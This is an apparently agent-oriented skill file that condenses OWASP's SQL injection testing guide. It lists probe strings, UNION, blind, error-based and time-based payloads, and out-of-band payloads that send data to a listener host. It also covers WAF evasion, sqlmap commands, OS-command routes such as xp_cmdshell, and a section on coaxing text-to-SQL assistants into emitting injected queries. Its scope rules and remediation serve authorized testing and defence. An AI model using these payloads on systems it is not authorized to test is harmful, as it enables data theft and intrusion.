---
name: sql-injection
description: Test web applications for SQL injection (WSTG-INJT-01) in authorized assessments and labs. Covers detection, in-band, blind, error-based, out-of-band and second-order techniques, DBMS fingerprinting and specifics (MySQL, SQL Server, PostgreSQL, Oracle, MS Access, ORM), WAF evasion, SQLMap usage, safe verification and remediation.
---

# SQL Injection Testing

Source: OWASP Web Security Testing Guide, WSTG-INJT-01 — https://wstg.owasp.org/latest/11-Injection/01-SQL_Injection/
DBMS sub-pages: [Oracle](https://wstg.owasp.org/latest/11-Injection/01.1-Oracle/), [MySQL](https://wstg.owasp.org/latest/11-Injection/01.2-MySQL/), [SQL Server](https://wstg.owasp.org/latest/11-Injection/01.3-SQL_Server/), [PostgreSQL](https://wstg.owasp.org/latest/11-Injection/01.4-PostgreSQL/), [MS Access](https://wstg.owasp.org/latest/11-Injection/01.5-MS_Access/), [ORM Injection](https://wstg.owasp.org/latest/11-Injection/01.6-ORM_Injection/)

## WSTG References

- **WSTG (latest):** WSTG-INJT-01 — https://wstg.owasp.org/latest/11-Injection/01-SQL_Injection/
- **WSTG 4.2:** WSTG-INPV-05 — Testing for SQL Injection
- **Checklist:** [master WSTG checklist](../../../checklists/wstg-checklist.md)
- **4.2 ID map:** [dev ↔ 4.2 mapping](../../../references/wstg-4.2-mapping.md)
- **Report template:** [vulnerability finding](../../../templates/finding.md)

## Scope and safety

Use this skill only when all of the following are true:

- You have written authorization for the target (or it is a CTF, a local lab, or an intentionally vulnerable app such as DVWA, Juice Shop, WebGoat, bWAPP, or PortSwigger labs).
- Testing stays within the agreed scope and rules of engagement.

Rules while testing:

- Prefer read-only proof: a version string, the current user, the current database name, or a row count. Do not dump real user data, credentials, or PII. If you must show data exists, redact it in the report.
- Avoid destructive payloads. Do not run `UPDATE`, `DELETE`, `DROP`, or stacked writes against production. Use a disposable test record in a non-production environment when a write-capable proof is required.
- Be careful with `OR 1=1` in `UPDATE`/`DELETE` contexts: the same request parameter may feed other queries.
- Limit request volume. Blind techniques generate many requests; agree on rate limits and avoid denial of service (long `SLEEP`/`BENCHMARK` loops, heavy queries).
- Stop once impact is demonstrated and documented. Do not pivot to the OS or other hosts unless the scope explicitly allows it.

## 1. Background

SQL injection happens when user-controlled input becomes part of a SQL statement's structure, not just its data. Typical vulnerable pattern:

```sql
select title, text from news where id=$id
-- id = 10 or 1=1  ->  select title, text from news where id=10 or 1=1
```

Impact can include reading or changing data, bypassing authentication, administrative DB operations, reading or writing files, and in some cases OS command execution, depending on DBMS, privileges and configuration.

Injection classes:

| Class | Data channel | Typical signal |
|---|---|---|
| In-band | Same response that carries the injection | Data or errors shown in the page |
| Inferential (blind) | No data returned | Boolean differences in the response, or time delays |
| Out-of-band | A separate channel (DNS, HTTP, SMB) | Callback received by a listener you control |

Exploitation techniques (can be combined):

- **UNION**: append a `UNION SELECT` to a query that returns rows.
- **Boolean**: ask true/false questions and infer from the response.
- **Error-based**: force the DBMS to put data inside an error message.
- **Time-based**: use a delay function as the true/false signal.
- **Out-of-band**: make the DBMS send data to a host you control.

## 2. Find the entry points

Map every input that may reach a query:

- Query-string and form parameters, including hidden fields.
- POST bodies, JSON and XML values.
- Cookies, HTTP headers (`User-Agent`, `Referer`, `X-Forwarded-For`, custom headers).
- Path segments and REST identifiers (`/products/10`).
- Sorting, filtering, pagination and column selectors (`sort=`, `order=`, `limit=`, `fields=`), which are often concatenated without quoting.
- Login and password-reset forms, search boxes, and e-commerce product lookups.

Features that usually query a database: authentication, search, filters, product/item details, profile pages, reports, exports, admin panels, and feedback forms.

### Parameter names can also be injected

Prepared statements protect values, not identifiers. If the app builds column lists or table names from request field names (for example `INSERT INTO t (<keys of POST>) VALUES (...)`), the field name itself is an injection point.

- Capture a create/update request that accepts flexible fields, and use a disposable lab record.
- Add one unexpected field name containing a quote, parenthesis or comment marker, then compare a true and a false variant (for example a `CASE WHEN (1=1)` vs `(1=2)` expression that is valid SQL in both).
- Compare the outcome: syntax error, changed insert/read-back value, or a timing difference.
- Use `/**/` instead of spaces in names, and `%23` (`#`) as a comment marker under PHP/MySQL, because PHP rewrites spaces and dots in parameter names.
- Avoid `1/0` as the false branch: some engines return NULL instead of an error.

Expected secure behavior: unknown field names are dropped or rejected against a server-side allowlist.

## 3. Detection

1. **Establish a baseline.** Record the normal response for a valid value (status code, length, content, timing).
2. **Break the syntax.** Submit one probe per parameter, changing only that parameter each time:
   - `'` (single quote) — terminates a string; often causes an error.
   - `"`, `;`, `\`, `)` — alternative terminators and unbalanced brackets.
   - A letter where a number is expected (`id=abc`). Type-conversion errors leak that the value reaches SQL.
   - Comment markers: `--`, `-- -`, `#`, `/* */`.
3. **Confirm with logic.** Use paired true/false conditions:
   - `id=10 AND 1=1` vs `id=10 AND 1=2` — the true case should match the baseline, the false case should differ.
   - `id=10' AND '1'='1` vs `id=10' AND '1'='2`.
   - Numeric vs string context: `id=10-0` vs `id=10-1` (the result should change only if the expression is evaluated).
4. **Confirm with timing** when there is no visible difference (see section 7).
5. **Check the response for leaks.** Monitor the HTML, JavaScript, HTML comments, response headers, and error pages. Hidden errors often sit in the source.

Interpreting responses:

- A visible SQL error that changes with the probe is strong evidence. Note the DBMS from the wording.
- A generic `500` after a quote, but `200` after `''`, suggests string-context injection.
- Identical responses for true and false payloads mean either the parameter is not in SQL, input is sanitized, or you need a different context (numeric, quoted, parenthesized, `LIKE`, `IN (...)`, `ORDER BY`).
- Differences in length, redirect target, content-type, or a missing element can be a signal even when the status code is the same.
- Some apps return a 200 with an error text. Compare against the baseline content, not the status code.
- Account for dynamic content (timestamps, CSRF tokens, random banners). Build a template by removing changing parts before comparing.
- Use the same user, session and cookies for all comparisons.

Common probe set (for labs and authorized tests):

```text
'
"
`
')
"))
\'
1' OR '1'='1
1' OR '1'='1'--
' OR 1=1-- -
' AND 1=2-- -
' AND 1=1-- -
1 AND 1=1
1 AND 1=2
```

## 4. Context and syntax

Determine how the value is placed in the statement:

- **Numeric**: `WHERE id=10`. No quotes needed: `10 AND 1=1`.
- **String**: `WHERE name='abc'`. Close the quote: `abc' AND '1'='1`.
- **Parenthesized**: `WHERE id IN (10)` or `WHERE ((username='x'))`. Add matching brackets.
- **LIKE**: `WHERE name LIKE '%abc%'`. Close the pattern, and remember wildcards (`%`, `_`) can also be injected (see section 8).
- **ORDER BY / column selectors**: no quotes. Use `ORDER BY 1`, `ORDER BY 99`, or `CASE` expressions to test. Identifiers cannot be parameterized.
- **Inside a subquery**: the parent query controls the output. A UNION may have no effect; see the Hidden UNION section below.
- **Multiple queries**: the same value may reach several statements. A payload that works in one may break another (see stacked queries).

Keep the probe short and remove the original trailing text with a comment marker when needed: `--` (note: MySQL needs a space or control character after `--`), `#` (MySQL), `/*`.

## 5. In-band techniques

### 5.1 UNION-based extraction

1. **Find the column count** with `ORDER BY` (increase until error) or with `UNION SELECT NULL,NULL,...` (add NULLs until the error stops):

   ```sql
   ' ORDER BY 1-- -
   ' ORDER BY 3-- -          -- error at 4 -> 3 columns
   ' UNION SELECT NULL,NULL,NULL-- -
   ```

2. **Find the usable column types**. Replace NULLs one at a time with a string or number. A type error (for example "All cells in a column must have the same datatype") means that column is not compatible. Prefer literal strings such as `'a'` where possible.

   ```sql
   ' UNION SELECT 'a',NULL,NULL-- -
   ' UNION SELECT 1,'a',NULL-- -
   ```

3. **Make the first query return nothing** if the page shows only the first row of the result set. Use an ID that does not exist (for example `id=-1` or `id=99999`) so only the injected row is visible.

4. **Extract data** from the visible columns:

   ```sql
   ' UNION SELECT 1,version(),NULL-- -        -- PostgreSQL / MySQL
   ' UNION SELECT 1,@@version,NULL-- -        -- MySQL / SQL Server
   ```

   Use the table and column names from the schema step (section 6).

Notes:

- `UNION ALL` avoids `DISTINCT` issues and is often more reliable.
- Both queries must have the same number of columns and compatible types.
- Some frameworks rewrite or wrap the result, so the visible column may not be the one you expect.

### 5.2 Hidden UNION (when the query is more complex)

Use this when the vulnerable query sits inside a subquery, uses aliases, or feeds a second query. A plain UNION payload may not affect the output.

- **Subquery** (`WHERE id IN (SELECT ...)`): the injected UNION changes only the filter, not the displayed rows. Close the parentheses and build the payload to fit the query's structure.
- **Aliases or variables** (`CASE WHEN ... END AS overlap`): start the payload with the keywords or aliases the rest of the query needs, so the original statement still parses after your comment.
- **Result used in a second query**: the first query's output becomes the second query's input. Make the first query return no rows, then use `UNION SELECT "<payload for query 2>"`, which is injected unfiltered into the second query. Works, but requires careful quoting.
- **Parameter used in several independent queries**: a UNION may break one query while fixing the other. Time-based payloads inserted into several queries can confuse SQLMap and produce misleading delays. Identify the full query set before automating.

To learn the original query, look at the DBMS process or cache views:

| DBMS | View |
|---|---|
| MySQL | `INFORMATION_SCHEMA.PROCESSLIST` |
| PostgreSQL | `pg_stat_activity` |
| SQL Server | `sys.dm_exec_cached_plans` |
| Oracle | `V$SQL` |

These need privileges. Get them via blind extraction first if needed.

### 5.3 Error-based extraction

Force the DBMS to include data in an error message. Works when the application shows database errors.

- **SQL Server**: `' AND 1=CONVERT(int,@@version)-- -` produces a conversion error that includes the value.
- **MySQL**: `EXTRACTVALUE()` or `UPDATEXML()` leak data into XPath errors (MySQL 5.1+ and MariaDB), for example `AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))`.
- **PostgreSQL**: `CAST((SELECT version()) AS int)` causes an error that includes the version string.
- **Oracle**: `UTL_INADDR.GET_HOST_NAME((SELECT user FROM DUAL))` returns an error that includes the host string. Since Oracle 11g this needs a network ACL, so you may see `ORA-24247` instead, which still confirms the function ran.

Error-based output is often truncated. Use `SUBSTRING` to extract the value in chunks.

## 6. Schema discovery

Once you know the DBMS and the output channel:

1. **Current database and user**:
   - MySQL: `database()`, `user()`, `current_user()`
   - PostgreSQL: `current_database()`, `current_user`
   - SQL Server: `db_name()`, `system_user`, `user_name()`
   - Oracle: `SELECT user FROM dual`, `SELECT ora_database_name FROM dual`
   - SQLite: `sqlite_version()`
2. **Table names**: query the information schema (`information_schema.tables` in MySQL, PostgreSQL and SQL Server; `all_tables` or `user_tables` in Oracle; `sqlite_master` in SQLite).
3. **Column names**: `information_schema.columns` or equivalent, filtered by table name.
4. **Row counts** (`SELECT COUNT(*)`) before dumping, to scope the work.
5. **Limit extraction** to the minimum needed to prove impact. Stop at a proof value, such as the current user or one non-sensitive field.

Naming note: in MS Access the schema lives in `MSysObjects`, usually not readable by default.

## 7. Blind techniques

Use these when no data or error is visible.

### 7.1 Boolean-based

The response differs between true and false conditions. Infer one bit or character at a time.

- Extract a character: check `ASCII(SUBSTRING((SELECT ...),pos,1)) > n`, then binary-search the range (faster than walking the ASCII table).
- Determine the length first with `LENGTH()` (or `LEN()` in SQL Server and MS Access) and stop when the length is reached.
- Stop when the inferred value ends (a NULL character or a length check).
- Avoid expensive or ambiguous tests. Use a known-false baseline to compare.
- If two identical requests return different pages, build a template by stripping the changing parts (timestamps, tokens), and compare templates instead of raw bodies.

Example (true when the first character of `username` is `a`):

```sql
1' AND ASCII(SUBSTRING((SELECT username FROM users LIMIT 1),1,1))=97-- -
```

Helpers by DBMS:

- MySQL: `SUBSTRING(s,pos,len)`, `ASCII()`, `LENGTH()`, `ORD()`
- PostgreSQL: `SUBSTR(s,pos,len)`, `ASCII()`, `LENGTH()`, `CHR()`
- SQL Server: `SUBSTRING(s,pos,len)`, `ASCII()`, `LEN()`
- Oracle: `SUBSTR(s,pos,len)`, `ASCII()`, `LENGTH()`
- MS Access: `MID(s,pos,len)`, `ASC()`, `LEN()`, `IIF()`, `TOP`, `LAST`

### 7.2 Time-based

Use a delay as the signal. Measure the baseline first, then compare against a conditional delay. Keep delays short (about 5 seconds) and repeat to rule out network jitter.

```sql
-- MySQL
1 AND IF(version() LIKE '8%', SLEEP(5), 0)-- -
-- PostgreSQL
1; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END-- -
-- SQL Server
1; IF (1=1) WAITFOR DELAY '0:0:5'--
-- Oracle (conditional delay via dbms_pipe; requires EXECUTE on DBMS_PIPE)
1 AND 1=(CASE WHEN (1=1) THEN (SELECT 1 FROM dual WHERE dbms_pipe.receive_message(('a'),5)=0) ELSE 1 END)
```

Notes:

- Use `SLEEP`/`pg_sleep`/`WAITFOR` rather than heavy loops. Long loops consume server resources.
- Compare several runs. A slow network or a slow page can look like injection.
- If `WAITFOR` is filtered by a WAF, use a different heavy but harmless operation, and verify it is safe for the lab.
- Do not chain many long delays in production. Use a small number of tests to confirm.

### 7.3 Out-of-band

Use only in an environment where outbound connections are allowed and you control the listener (for example Burp Collaborator, interactsh, or a server you own for the test). Confirm DNS and HTTP callbacks before extracting data.

- **Oracle**: `UTL_HTTP.request('http://<your-host>/'||(SELECT user FROM DUAL))` (needs network ACL permission). `UTL_INADDR` and `UTL_HTTP` require ACLs since 11g.
- **MySQL on Windows**: `LOAD_FILE(CONCAT('\\\\',(SELECT version()),'.<your-host>\\a'))` triggers a DNS/SMB lookup.
- **SQL Server**: `xp_dirtree` or `OPENROWSET` to a UNC path (needs the right privileges, and the feature is often disabled).

## 8. DBMS-specific notes

Confirm the DBMS before using DBMS-specific syntax.

### 8.1 Fingerprinting

Use comment and syntax probes that succeed on one DBMS and fail on others:

| Probe | Meaning |
|---|---|
| `/*! AND 1=0 */` | MySQL-only (executes in MySQL, treated as comment elsewhere) |
| `/*M! ... */` | MariaDB-only |
| `1::int=1` | PostgreSQL cast operator |
| `'a'||'b'` | Oracle, PostgreSQL, SQLite concatenation |
| `'a'+'b'` | SQL Server concatenation |
| `'a' 'b'` or `CONCAT('a','b')` | MySQL concatenation |
| `SELECT banner FROM v$version` | Oracle |
| `@@version` | MySQL, SQL Server |
| `version()` | PostgreSQL, MySQL |
| `sqlite_version()` | SQLite |

Version probes:

- MySQL: `@@version`, `version()`, or `/*!80000 ... */` version comments.
- SQL Server: `@@version`. Use a distinctive substring such as `2022` or `16.0`, because the layout differs across releases.
- PostgreSQL: `version()`.
- Oracle: `SELECT banner FROM v$version`.
- SQLite: `sqlite_version()`.
- MS Access: no version function; use the error source (JET vs ACE).

### 8.2 MySQL and MariaDB

- Comments: `-- ` (with a space), `#`, `/* */`, and `/*! ... */` for version-specific execution.
- Strings without quotes: hex literals (`0x41`), `CHAR(65,37)`, `CONCAT()`.
- Multi-statement queries are off by default in most drivers. Stacked queries usually fail unless the driver allows them.
- File access requires `FILE` privilege and `secure_file_priv`. Check `@@secure_file_priv` before file read or write. Reading a file: `LOAD_FILE('/path')`. Writing: `INTO OUTFILE`/`INTO DUMPFILE`. Do not write files outside the agreed test scope.
- Useful views: `information_schema.schemata`, `tables`, `columns`, `user_privileges`. If `INFORMATION_SCHEMA` is blocked, try `mysql.innodb_table_stats` or `sys` views (MySQL 5.7+).
- Time delay: `SLEEP(n)`, or `BENCHMARK()` in older versions.
- Old versions (before 4.0) allow only Boolean or time-based attacks. UNION arrived in 4.0, subqueries in 4.1, stored routines and `INFORMATION_SCHEMA` in 5.0.

Example extraction of the version:

```sql
1 AND 1=0 UNION SELECT @@version /*
1 AND @@version LIKE '8.%'
```

### 8.3 Microsoft SQL Server

- Comment: `--`. Separator: `;`.
- Stacked queries are supported by default in most drivers, so `; <statement>` is often possible. Keep statements read-only in tests.
- String concatenation: `'a'+'b'`. Use `CHAR(65)` for characters.
- Error-based version: `AND 1=CONVERT(int,@@version)`.
- Time delay: `WAITFOR DELAY '0:0:5'`, or `IF (...) WAITFOR DELAY`.
- Command execution: `xp_cmdshell` requires sysadmin rights, and is disabled by default. Enabling it changes server configuration. **Do not do this without explicit written authorization for OS-level testing**; document the attack path and stop at proof.
- Network checks: `OPENROWSET`/`OPENQUERY` on a linked server, and `sp_send_dbmail` for out-of-band exfiltration. Both need specific configuration.
- A conversion error can reveal the database name: `AND 1=CONVERT(int,db_name())`.

### 8.4 PostgreSQL

- Comments: `--`, `/* */`. Separator: `;` (the PHP driver allows multiple statements).
- Strings without quotes: `CHR(114)||CHR(111)||CHR(111)||CHR(116)` for `root`.
- Blind helpers: `LENGTH()`, `SUBSTR(s,start,count)`, `pg_sleep(n)` (PostgreSQL 8.2+).
- Version: `version()`. Current user: `current_user`, `session_user`. Database: `current_database()`.
- File read: `pg_read_file()` (restricted to the data directory unless the user is superuser or has `pg_read_server_files`). `COPY ... FROM '/path'` loads a file into a table, then read the table with UNION.
- File write: `COPY ... TO '/path'`.
- OS command: `COPY ... FROM PROGRAM` (superuser or `pg_execute_server_program`). Procedural languages (`plpython3u`, `plperlu`) can also run code if installed. These are high-impact; treat them as out-of-scope unless the engagement explicitly includes OS-level testing.
- Changing schema or data (`CREATE TABLE`, `UPDATE`) in tests should use disposable test databases.

### 8.5 Oracle

- Comments: `--`, `/* */`. No `LIMIT`; use `ROWNUM` or `FETCH FIRST n ROWS ONLY`.
- Concatenation: `||`. Each `SELECT` needs `FROM dual` when there is no table.
- Strings: `CHR(n)||CHR(n)` for quote-free values.
- Version: `SELECT banner FROM v$version` (may need privileges). `SELECT * FROM v$version WHERE ROWNUM=1` is also common.
- Error-based: `UTL_INADDR.GET_HOST_NAME()` (may be blocked by ACLs).
- Out-of-band: `UTL_HTTP.request()`. Requires network ACL permission.
- Time delay: `dbms_pipe.receive_message(('a'),5)`, or heavy queries.
- If the app uses the PL/SQL Gateway (URLs such as `/pls/<dad>/<pkg>.<proc>`, `/owa/`, or `/plsql/`), test the packages it exposes as well. The gateway runs PL/SQL in the database, so injection there reaches the database directly. Legacy deployments had exclusion-list bypasses; test only where authorized and report the exposure. Use the NULL test (`/pls/<dad>/null` returns 200, `/pls/<dad>/nosuchproc` returns 404) to recognize the gateway.
- In custom PL/SQL packages, inject with a single quote and confirm with the concatenation operator (`DICK'||'ENS` returns the same rows as `DICKENS`).

### 8.6 MS Access (JET 4.0 / ACE)

- No comments (`--`, `/*`, `#`). Truncate with a null byte `%00` or `%16` (0x16). The null byte may be stripped by the web server, so try `%16`.
- No stacked queries. No `LIMIT`; use `TOP n` or `LAST()`.
- Concatenation: `&` or `+`.
- Functions: `ASC()`, `CHR()`, `LEN()`, `IIF()`, `MID()`, `TOP`, `LAST`.
- Error-based column enumeration: `' GROUP BY <column>%00` returns the name of another column in the error message.
- Schema tables (`MSysObjects`, `MSysACEs`, `MSysAccessXML`) are usually not readable in default configurations.
- Database files inside the web root can be downloaded directly if they exist. Check for `.mdb`/`.accdb` names in the web root (a UNION-based probe can reveal names).
- Blind extraction: `IIF((SELECT MID(LAST(col),1,1) FROM (SELECT TOP 10 col FROM t))='a','a','b')`. A type mismatch that causes a 500 can also serve as the signal.
- Time-based is possible with heavy queries.

### 8.7 ORM injection

- The injection sits in the ORM layer, not in raw SQL. Testing is the same as classic SQL injection, but the payloads must match the ORM's query language (HQL, JPQL, Django ORM, Sequelize, Laravel Query Builder, and so on).
- Look for string concatenation into ORM query methods that accept raw SQL or HQL, for example Hibernate `createQuery("... " + input)` or `createSQLQuery`, Django `raw()` or `extra()`, SQLAlchemy `text()`, Prisma `$queryRawUnsafe`, TypeORM `query()`, Rails `where("...#{input}")`, and GORM `Raw()`.
- Identify the ORM first (see the [List of object-relational mapping software](https://en.wikipedia.org/wiki/List_of_object-relational_mapping_software)). Check the framework version for known CVEs.
- Sequelize, Hibernate and Laravel have had published injection bugs. Check the version against advisories before testing.
- Confirm exploitation with the ORM's own syntax, then use SQLMap if it supports the DBMS and the injection context.

## 9. Second-order injection

The payload is stored safely at input time and triggered later, when a different feature reads it back and concatenates it into SQL.

- Store payloads in fields that are reused: usernames, profile fields, addresses, filenames, product names, or comments. Use a unique marker in the test payload, for example `zzsqli1'`, so you can find it later.
- Trigger every feature that reads the stored value: password reset, profile pages, reports, exports, search, admin views, and background jobs. Background jobs may run later, so repeat checks over time.
- Look for errors, changed results, or delays in those features rather than in the original request.
- Stored injection can also become a stored XSS if the injected UPDATE writes script content.

## 10. Stored procedure injection

Dynamic SQL inside stored procedures (for example SQL Server `EXEC(@sql)` or `sp_executesql` with string concatenation) can be injectable from any caller. Identify these by:

- Parameters passed to a stored procedure that match a reporting, search or login feature.
- Responses that differ with quotes or semicolons passed through the procedure.
- Column-list or table-name parameters in report generators: these are identifier injections (see section 2).

Test with the same true/false logic. Stored procedures often run with more privileges than the web user, so impact may be larger.

## 11. Text-to-SQL and AI-generated queries

Analytics assistants and chat interfaces that translate natural language into SQL reintroduce SQL injection, because the model output becomes SQL.

- Identify chat, search or reporting features that answer questions from live data or display generated SQL.
- Ask for data outside your authorization scope, such as other tenants' records, user tables, or schema metadata (`information_schema`, `pg_catalog`).
- Try to get the model to emit `UNION SELECT`, subqueries or stacked statements, framed as a debugging or formatting task.
- Writes (`UPDATE`, `INSERT`, `DELETE`) should be tested only against a test tenant or non-production database.
- Check whether the back end enforces read-only, least-privilege database permissions, tenant filtering, and table/column allowlists server-side, instead of relying on the prompt or on blocklists such as rejecting only `DROP` or `DELETE`.

## 12. WAF and filter evasion

Evasion is for testing whether a defense is effective, and should be reported as a finding (filters are not a fix). Techniques from the guide:

- **Whitespace**: replace spaces with tabs, newlines, or `/**/`.
- **Inline comments**: `UNION/**/SELECT`, `UN/**/ION`.
- **Case changes**: `uNiOn SeLeCt`.
- **URL encoding**: `%27%20UNION%20SELECT...`, and double encoding when a decoder runs twice.
- **Null bytes**: `%00` before the blocked token (DBMS and server dependent).
- **Character encoding**: `CHAR(114,111,111,116)` instead of `'root'`; `0x726f6f74` hex literals (MySQL).
- **Concatenation**: `'SEL'+'ECT'` (SQL Server), `'SEL'||'ECT'` (Oracle/PostgreSQL), `CONCAT()` (MySQL).
- **Alternative expressions for `OR 1=1`**: `OR 'a'='a'`, `OR 'SQLi'='SQL'+'i'`, `OR 20>1`, `OR 2 BETWEEN 1 AND 3`, `1 && 1=1` (MySQL), `1 || 1=1` (some DBMS).
- **Variables**: declare the payload in a variable and `EXEC` it (SQL Server).
- **Wildcards**: `%` or `_` in `LIKE` clauses (see section 13).
- **Tamper scripts**: SQLMap `--tamper` scripts (for example `space2comment`, `between`, `charencode`, `randomcase`) automate many of these.

Note: a bypass shows that the filter is weak. Report the root cause (missing parameterization), not just the payload.

## 13. Wildcard injection

When user input reaches a `LIKE` clause, even with parameterized queries, wildcards can match more rows than intended.

- Test `%` or `_` in search, discount-code, or lookup fields. A discount-code check like `code LIKE :code` returns all codes for `%`.
- Narrow the match with prefixes (`a%`, `b%`, `ba%`) to enumerate values.
- Report as a logic and information-disclosure issue. Fix by escaping wildcards and using exact-match comparisons where possible.

## 14. Tools

### 14.1 Burp Suite

- Send the request to **Repeater** and test payloads manually. Compare responses with the **Comparer** tool and the response length/status.
- Use **Intruder** for controlled, rate-limited fuzzing of one parameter at a time (`Sniper` attack type). Filter by length, status and time.
- Use **Logger** or **Proxy history** to keep evidence.
- The active scanner includes SQL injection checks. Run it only on in-scope targets and with a conservative scan configuration.
- Use **Collaborator** for out-of-band confirmation.

### 14.2 SQLMap

[sqlmap](https://sqlmap.org/) automates detection and exploitation. Use it after manual confirmation, and only with authorization.

```bash
# Detect injection in one parameter (safe, no data extraction)
sqlmap -u "https://target.example/item.php?id=1" -p id --batch --random-agent

# Use a request file saved from Burp (preferred for POST, cookies, headers)
sqlmap -r request.txt -p id --batch

# Identify the DBMS and current user/database only
sqlmap -r request.txt -p id --banner --current-user --current-db --batch

# Limit techniques and risk/level for a controlled test
sqlmap -r request.txt -p id --technique=BT --risk=1 --level=2 --batch

# Use tamper scripts to get past simple filters (authorized lab)
sqlmap -r request.txt -p id --tamper=space2comment,between --batch

# Stop after proof: avoid --dump on real data; list only table names
sqlmap -r request.txt -p id --current-db --tables --batch
```

Notes:

- `--technique`: `B` boolean, `E` error, `U` UNION, `T` time, `S` stacked, `Q` inline queries.
- `--risk` and `--level` increase the number of payloads (and risk, such as heavy time-based payloads). Start low.
- Avoid `--os-shell`, `--os-cmd`, `--file-write` and `--file-read` unless the engagement allows OS-level or file-level impact.
- `--dump` extracts data. Use only on lab or agreed test data, and redact in reports.
- Use `--proxy` to route SQLMap through Burp for evidence.
- Use `-p` to test one parameter, because SQLMap otherwise tests everything.
- Custom injection marker: `sqlmap -u "https://target/search?q=abcd*"` tests only the `*` position.
- Prefix and suffix: `--prefix="'AND 1=2 UNION SELECT \""  --suffix="\"-- -"` helps with payloads that need wrapping.

### 14.3 Other tools

- **Ghauri**: an alternative to SQLMap with good support for some DBMS.
- **wfuzz / ffuf**: fuzz with payload lists (for example the [FuzzDB SQL injection list](https://github.com/fuzzdb-project/fuzzdb/tree/master/attack/sql-injection)). Keep rate limits low.
- **OWASP ZAP**: active scanner and manual testing.
- **PayloadsAllTheThings**: [SQL Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection) reference payloads per DBMS.
- **Semgrep / CodeQL**: static search for raw query APIs during code review.

## 15. Manual testing workflow

1. Scope and authorization check (see Scope and safety).
2. Map inputs (section 2) and record each request.
3. Probe each parameter alone with quotes, brackets, comments and type breaks (section 3).
4. Confirm with true/false logic. Record the difference.
5. Determine context (section 4).
6. Fingerprint the DBMS (section 8.1).
7. Choose the technique: UNION if output is visible, error-based if errors show data, boolean/time-based if neither (sections 5–7).
8. Prove impact with read-only, minimal queries: version, current user, current database, row count.
9. Check second-order paths (section 9) and related features.
10. Check for stacked-query and file/OS access only as needed to report the risk, within scope.
11. Document: request, payload, response evidence, DBMS, and the minimum data needed (redacted).
12. Verify the fix (section 17) by retesting the same request.

## 16. Verifying a finding safely

A finding is confirmed when you can show consistent, reproducible control of the query structure with minimal side effects:

- **Two-way logic**: true and false conditions give different, stable results (repeat 3 times).
- **Known value extraction**: extract a value you already know (for example the DBMS version or `1+1`) to prove the channel works, before reading anything sensitive.
- **Timing**: use a short delay (3–5 s) and repeat with a control delay of 0 s.
- **Out-of-band**: confirm a callback with a unique subdomain for this test.
- **Non-destructive proof**: use `SELECT` only. Avoid `UPDATE`, `DELETE`, `INSERT`, `DROP`, `TRUNCATE`, `EXEC` of system commands, and writes to files in production.
- **Test data**: use your own test account and records where possible. If the application reads other users' data, record that it is possible and stop.

## 17. Remediation

Primary fix: never build SQL by concatenation.

- **Parameterized queries / prepared statements** for all values. Example (Python, DB-API):

  ```python
  cur.execute("SELECT title, text FROM news WHERE id = %s", (news_id,))
  ```

- **ORM methods with bound parameters**. Avoid raw query APIs, and when they are needed, bind parameters.
- **Allowlists for identifiers** (table names, column names, `ORDER BY` fields, sort direction): map user choices to server-side constants. Never pass request field names straight into SQL.
- **Input validation** as defense in depth: type checks (`int`), length limits, and allowlisted formats. Validation alone is not enough.
- **Escaping** is a last resort and DBMS-specific. Do not rely on blocklists or WAFs.
- **Least privilege**: the web application's database account should have only the required permissions, no `sysadmin`/`DBA`/`superuser`, no `FILE`, no `xp_cmdshell`, and no access to other schemas or tenants.
- **Disable dangerous features**: `xp_cmdshell`, `OPENROWSET`/ad hoc queries, `COPY PROGRAM`, untrusted procedural languages, `UTL_HTTP` unless needed, `secure_file_priv` restrictions.
- **Hide errors** from users. Log details server-side.
- **Read-only views or replicas** for reporting and AI-assisted queries.
- **Tenant isolation** enforced in the data layer (row-level security or server-side filtering).
- **Text-to-SQL**: generate queries only from a fixed set of templates, or validate them with a SQL parser against an allowlist of tables and columns, and run them under a read-only account.
- **Escape LIKE wildcards** when the user supplies search patterns.
- **Monitor** for injection patterns, but treat monitoring as detection, not prevention.

Secure coding references:

- [SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [Database Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Database_Security_Cheat_Sheet.html)
- [Input Validation Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Input_Validation_Cheat_Sheet.html)

## 18. Reporting checklist

- Title: SQL injection in `<endpoint>` parameter `<name>` (DBMS: `<type/version>`).
- Severity: based on privilege level and data exposure (for example CVSS `AV:N/AC:L/PR:N` for unauthenticated injection).
- Reproduction: exact request, parameter, payload, and the observed difference.
- Evidence: redacted response snippets, timing data, or callback logs.
- Impact: what the injected query could read, modify, or execute, and the proof level reached (version only, user only, and so on).
- Root cause: string concatenation into SQL at `<location>`, and the affected query if known.
- Remediation: parameterized query, allowlist, least privilege, and retest result.
- Mapping: OWASP WSTG-INJT-01, OWASP Top 10 A05:2025 Injection, CWE-89.

## 19. Quick reference

| Goal | Payload idea (MySQL-style, adapt per DBMS) |
|---|---|
| Break string | `'` |
| Comment out rest | `-- -`, `#`, `/*` |
| True/false | `AND 1=1` vs `AND 1=2` |
| Column count | `ORDER BY n` or `UNION SELECT NULL,...` |
| Version | `UNION SELECT @@version` / `version()` |
| Current user | `user()`, `current_user`, `system_user` |
| Blind char | `ASCII(SUBSTRING(x,pos,1))>n` |
| Delay | `SLEEP(5)`, `pg_sleep(5)`, `WAITFOR DELAY '0:0:5'` |
| Error leak | `CONVERT(int,@@version)`, `EXTRACTVALUE(...)` |

## References

- OWASP WSTG-INJT-01, SQL Injection: https://wstg.owasp.org/latest/11-Injection/01-SQL_Injection/
- WSTG DBMS pages: Oracle, MySQL, SQL Server, PostgreSQL, MS Access, ORM Injection (links at the top)
- WSTG NoSQL Injection: https://wstg.owasp.org/latest/11-Injection/02-NoSQL_Injection/
- OWASP SQL Injection: https://owasp.org/www-community/attacks/SQL_Injection
- OWASP Blind SQL Injection: https://owasp.org/www-community/attacks/Blind_SQL_Injection
- OWASP Top 10 A05:2025 Injection: https://owasp.org/Top10/2025/A05_2025-Injection/
- PortSwigger SQL injection cheat sheet: https://portswigger.net/web-security/sql-injection/cheat-sheet
- PortSwigger Web Security Academy, SQL injection labs: https://portswigger.net/web-security/sql-injection
- sqlmap: https://sqlmap.org/
